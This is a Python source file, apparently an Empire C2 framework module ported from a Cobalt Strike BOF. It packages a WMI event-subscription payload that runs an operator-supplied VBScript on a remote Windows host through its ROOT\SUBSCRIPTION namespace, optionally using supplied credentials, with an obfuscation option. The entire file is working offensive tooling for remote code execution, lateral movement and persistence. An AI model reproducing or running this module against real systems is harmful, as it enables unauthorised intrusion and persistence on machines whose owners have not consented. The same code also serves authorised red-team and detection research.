# Ported from Yaxser/CobaltStrike-BOF
#   https://github.com/Yaxser/CobaltStrike-BOF
#   Pinned SHA 8a2b2f02d245d99306a2e15de9d520ef143883ff

import base64

from empire.server.core.module_context import ModuleContext
from empire.server.core.module_models import ModuleResult
from empire.server.utils.bof_packer import process_arguments


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        module = context.module

        arch = params.get("Architecture", "x64")
        bof_file = module.bof.x86 if arch == "x86" else module.bof.x64
        bof_data = base64.b64encode(context.read_source_bytes(bof_file)).decode()

        target = params.get("Target", "")
        # The EventSub BOF passes its first argument straight to IWbemLocator::
        # ConnectServer, which expects a full WMI namespace path like
        # \\<host>\ROOT\SUBSCRIPTION (Yaxser's aggressor.cna does the same
        # pre-wrap).
        namespace = f"\\\\{target}\\ROOT\\SUBSCRIPTION" if target else ""

        vbscript = params.get("VBScript", "")
        is_current = int(params.get("IsCurrent", "0") or "0")
        # IsCurrent semantics follow WMI-EventSub.cpp / aggressor.cna:
        #   0 -> COAUTHIDENTITY is NULL, COM uses the current token.
        #   1 -> explicit Domain/Username/Password are passed.
        if is_current == 1:
            domain = params.get("Domain", "")
            username = params.get("Username", "")
            password = params.get("Password", "")
        else:
            domain = username = password = ""

        # BOF arg order: Target (namespace), Domain, Username, Password, VBScript,
        # IsCurrent. format_string 'ZZZZZi' = 5 wide (UTF-16LE) strings + 1 int.
        hex_data = process_arguments(
            module.bof.format_string,
            [namespace, domain, username, password, vbscript, is_current],
        )

        output = context.main_menu.modulesv2.format_bof_output(
            bof_data_b64=bof_data,
            hex_data=hex_data,
            agent_language=context.agent_language,
            obfuscate=context.obfuscate,
            entry_point=module.bof.entry_point or "go",
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
